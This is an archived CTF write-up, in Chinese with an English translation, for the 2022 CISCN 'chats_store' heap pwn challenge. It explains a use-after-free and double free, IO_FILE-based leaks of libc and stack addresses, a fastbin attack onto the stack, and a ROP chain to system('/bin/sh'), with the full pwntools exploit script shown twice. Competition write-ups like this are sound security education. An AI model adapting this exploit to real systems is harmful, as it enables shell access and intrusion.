---
title: '[2022CISCN]华南赛区分区赛 部分Pwn wp'
author: Csome
blog_name: Csome
blog_url: https://blog.csome.cc/
source_url: https://blog.csome.cc/p/2022CISCN-hn-wp
published_at: '2022-06-21'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: '[2022CISCN]华南赛区分区赛 部分Pwn wp - Csome'
license: 版权归原作者所有
content_hash: sha256:96ac3ae7dbc68fa8586f8aa11eca0cec05d0a5c44c547d049b86d3da94bcea39
---

> **原文标题**：[2022CISCN]华南赛区分区赛 部分Pwn wp
> **作者 / 博客**：Csome（[Csome](https://blog.csome.cc/)）
> **原文链接**：<https://blog.csome.cc/p/2022CISCN-hn-wp>
> **发布日期**：2022-06-21 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

455 字

2 分钟

阅读量 --

 [![Hits](./images/01.svg)](https://hits.sh/blog.csome.cc/p/2022CISCN-hn-wp)

[2022CISCN]华南赛区分区赛 部分Pwn wp [2022CISCN] South China Regional Qualifier - Partial Pwn Writeup

2022-06-21

[CTF](/archive/?category=CTF)

/

 [CTF](/archive/?tag=CTF)

/

 [Pwn](/archive/?tag=Pwn)

/

 [CISCN](/archive/?tag=CISCN)

# chats_store

## 题目

<https://gitee.com/csomebro/ctftask/blob/master/2022-06_CISCN/pwn.zip>

## 解题思路

堆题，libc 版本为 2.23 没有 tcache，观察 free 逻辑发现存在 uaf 和 doublefree，由于没有 edit 和 show 故使用 IO_FILE Attack 泄露 libc 基址。

![image-20220621162136685](./images/02.webp)

泄露成功后就是常规的 fastbin attack 打__malloc_hook，但是经过测试，one_gadget 一个都打不通，所以，不能采用 ogg 的方法。想到 rop 方法，构造 system (“/bin/sh”)，需要泄露栈地址故再次利用 IO_FILE 泄露 environ 中存的栈地址，之后构造偏移量将 fastbin 分配到栈上，最后写入 ROP 实现 getshell

## EXP

```python
from pwn import *import time
# getIO = lambda: process(['./ld-2.23.so', './chats_store'], env={'LD_PRELOAD':'./libc-2.23.so'})getIO = lambda: remote('43.138.52.3', 59000)context.log_level='debug'io = getIO()
def add(idx, size, content):    io.sendlineafter('> ', '1')    tmp = str(idx)    tmp += (8 - len(tmp)) * '\x00'    io.sendafter('chats No. > ', tmp)    io.sendlineafter('size> ', str(size))    io.sendafter('chats> ', content)    # time.sleep(0.5)
def free(idx):    io.sendlineafter('> ', '2')    io.sendlineafter('chats No. > ', str(idx))
while 1:    add(0, 0x28, 'aaaa')    add(1, 0x68, 'aaaa')    add(11, 0x68, 'aaaaa')    add(12, 0x28, 'aaa')    free(0)    add(0, 0x28, 'a'*0x28+'\xe1')    free(1)    add(0, 0x68, '\xdd\x15')
    add(20, 0x68, 'aaaa') # b    add(21, 0x68, 'aaaa') # a    add(22, 0x28, 'aaaa')    free(21)    free(20)    free(21)
    add(21, 0x68, '\x30')    add(22, 0x68, 'aaaa')    add(23, 0x68, 'aaaa')    add(24, 0x68, 'aaaa')    flag = 0xfbad1800    try:        add(25, 0x68, '\x00'*0x33 + p64(flag) + p64(0)*3 +'\x48')        inp = io.recv(200, timeout=2)        log.success('inp:'+inp)        break        _IO_2_stdout_ = u64(inp)        log.success('_IO_2_stdout_:'+hex(_IO_2_stdout_))        break    except:        io.close()        io = getIO()
inp = io.recvuntil('\x7f').ljust(8, '\x00')_IO_2_stdout_ = u64(inp)log.success('_IO_2_stdout_:'+hex(_IO_2_stdout_))libc_base = _IO_2_stdout_ - 0x3c56a3log.success('libc_base:'+hex(libc_base))
stdout_addr = libc_base + 0x3c55ddenviron = libc_base + 0x003C6F38add(20, 0x68, 'aaaa') # badd(21, 0x68, 'aaaa') # aadd(22, 0x28, 'aaaa')free(21)free(20)free(21)add(21, 0x68, p64(stdout_addr))add(22, 0x68, 'aaaa')add(23, 0x68, 'aaaa')add(24, 0x68,  '\x00'*0x33 + p64(flag) + p64(0)*3 +p64(environ) + p64(environ+0x10)*2)stack_addr =  u64(io.recv(8))log.success('stack_addr:'+hex(stack_addr))

# add(32, 0x68, 'aaaa')
target = stack_addr - 0x163 - 8add(20, 0x68, 'aaaa') # badd(21, 0x68, 'aaaa') # aadd(22, 0x28, 'aaaa')free(21)free(20)free(21)add(21, 0x68, p64(target))add(22, 0x68, 'aaaa')add(23, 0x68, 'aaaa')
libc = ELF('./libc-2.23.so')pop_rdi = 0x0000000000021112 + libc_basesys_addr = libc.sym['system'] + libc_basebinsh = 0x0018CE57 + libc_base
ropp = p64(pop_rdi) + p64(binsh) + p64(sys_addr)
# gdb.attach(io)
add(24, 0x68, 'a' * 0x43 + ropp)
# add(20, 0x68, 'aaaa') # b# add(21, 0x68, 'aaaa') # a# add(22, 0x28, 'aaaa')# free(21)# free(20)# free(21)# add(21, 0x68, p64(stdout_addr))# add(22, 0x68, 'aaaa')# add(23, 0x68, 'aaaa')# add(24, 0x68,  '\x00'*0x33 + p64(flag) + p64(0)*3 +p64(target) + p64(target+0x100)*2)
io.interactive()
```

## getFlag

![image-20220621162605176](./images/03.webp)

*Translate by [Kimi-K3](https://www.kimi.com)*

# chats_store

## Challenge

<https://gitee.com/csomebro/ctftask/blob/master/2022-06_CISCN/pwn.zip>

## Solution

A heap challenge with libc 2.23, which has no tcache. Examining the free logic reveals a UAF and a double free. Since there is no edit or show function, we use an IO_FILE attack to leak the libc base address.

![image-20220621162136685](./images/02.webp)

After the leak succeeds, it’s the usual fastbin attack against `__malloc_hook`. However, after testing, not a single one_gadget works, so we can’t take the one_gadget route. Instead, we go with ROP to construct `system("/bin/sh")`. This requires leaking a stack address, so we use IO_FILE again to leak the stack address stored in `environ`. Then we construct an offset to allocate a fastbin chunk on the stack, and finally write the ROP chain to get a shell.

## EXP

```python
from pwn import *import time
# getIO = lambda: process(['./ld-2.23.so', './chats_store'], env={'LD_PRELOAD':'./libc-2.23.so'})getIO = lambda: remote('43.138.52.3', 59000)context.log_level='debug'io = getIO()
def add(idx, size, content):    io.sendlineafter('> ', '1')    tmp = str(idx)    tmp += (8 - len(tmp)) * '\x00'    io.sendafter('chats No. > ', tmp)    io.sendlineafter('size> ', str(size))    io.sendafter('chats> ', content)    # time.sleep(0.5)
def free(idx):    io.sendlineafter('> ', '2')    io.sendlineafter('chats No. > ', str(idx))
while 1:    add(0, 0x28, 'aaaa')    add(1, 0x68, 'aaaa')    add(11, 0x68, 'aaaaa')    add(12, 0x28, 'aaa')    free(0)    add(0, 0x28, 'a'*0x28+'\xe1')    free(1)    add(0, 0x68, '\xdd\x15')
    add(20, 0x68, 'aaaa') # b    add(21, 0x68, 'aaaa') # a    add(22, 0x28, 'aaaa')    free(21)    free(20)    free(21)
    add(21, 0x68, '\x30')    add(22, 0x68, 'aaaa')    add(23, 0x68, 'aaaa')    add(24, 0x68, 'aaaa')    flag = 0xfbad1800    try:        add(25, 0x68, '\x00'*0x33 + p64(flag) + p64(0)*3 +'\x48')        inp = io.recv(200, timeout=2)        log.success('inp:'+inp)        break        _IO_2_stdout_ = u64(inp)        log.success('_IO_2_stdout_:'+hex(_IO_2_stdout_))        break    except:        io.close()        io = getIO()
inp = io.recvuntil('\x7f').ljust(8, '\x00')_IO_2_stdout_ = u64(inp)log.success('_IO_2_stdout_:'+hex(_IO_2_stdout_))libc_base = _IO_2_stdout_ - 0x3c56a3log.success('libc_base:'+hex(libc_base))
stdout_addr = libc_base + 0x3c55ddenviron = libc_base + 0x003C6F38add(20, 0x68, 'aaaa') # badd(21, 0x68, 'aaaa') # aadd(22, 0x28, 'aaaa')free(21)free(20)free(21)add(21, 0x68, p64(stdout_addr))add(22, 0x68, 'aaaa')add(23, 0x68, 'aaaa')add(24, 0x68,  '\x00'*0x33 + p64(flag) + p64(0)*3 +p64(environ) + p64(environ+0x10)*2)stack_addr =  u64(io.recv(8))log.success('stack_addr:'+hex(stack_addr))

# add(32, 0x68, 'aaaa')
target = stack_addr - 0x163 - 8add(20, 0x68, 'aaaa') # badd(21, 0x68, 'aaaa') # aadd(22, 0x28, 'aaaa')free(21)free(20)free(21)add(21, 0x68, p64(target))add(22, 0x68, 'aaaa')add(23, 0x68, 'aaaa')
libc = ELF('./libc-2.23.so')pop_rdi = 0x0000000000021112 + libc_basesys_addr = libc.sym['system'] + libc_basebinsh = 0x0018CE57 + libc_base
ropp = p64(pop_rdi) + p64(binsh) + p64(sys_addr)
# gdb.attach(io)
add(24, 0x68, 'a' * 0x43 + ropp)
# add(20, 0x68, 'aaaa') # b# add(21, 0x68, 'aaaa') # a# add(22, 0x28, 'aaaa')# free(21)# free(20)# free(21)# add(21, 0x68, p64(stdout_addr))# add(22, 0x68, 'aaaa')# add(23, 0x68, 'aaaa')# add(24, 0x68,  '\x00'*0x33 + p64(flag) + p64(0)*3 +p64(target) + p64(target+0x100)*2)
io.interactive()
```

## getFlag

![image-20220621162605176](./images/03.webp)

[2022CISCN]华南赛区分区赛 部分Pwn wp

<https://blog.csome.cc/p/2022CISCN-hn-wp/>

作者

Csome

发布于

2022-06-21

许可协议

[CC BY-SA 3.0](https://creativecommons.org/licenses/by-sa/3.0/)

[[2023NepCTF] Csome Writeup](/p/2023NepCTF/) [[2022gdCTF]jmp_rsp midpwn easyheap WP](/p/2022gdCTF-pwn/)

© 2026 Csome. All Rights Reserved. /
[RSS](/rss.xml) /
[Sitemap](/sitemap-index.xml)
Powered by
[Astro](https://astro.build) &
[Fuwari](https://github.com/saicaca/fuwari)
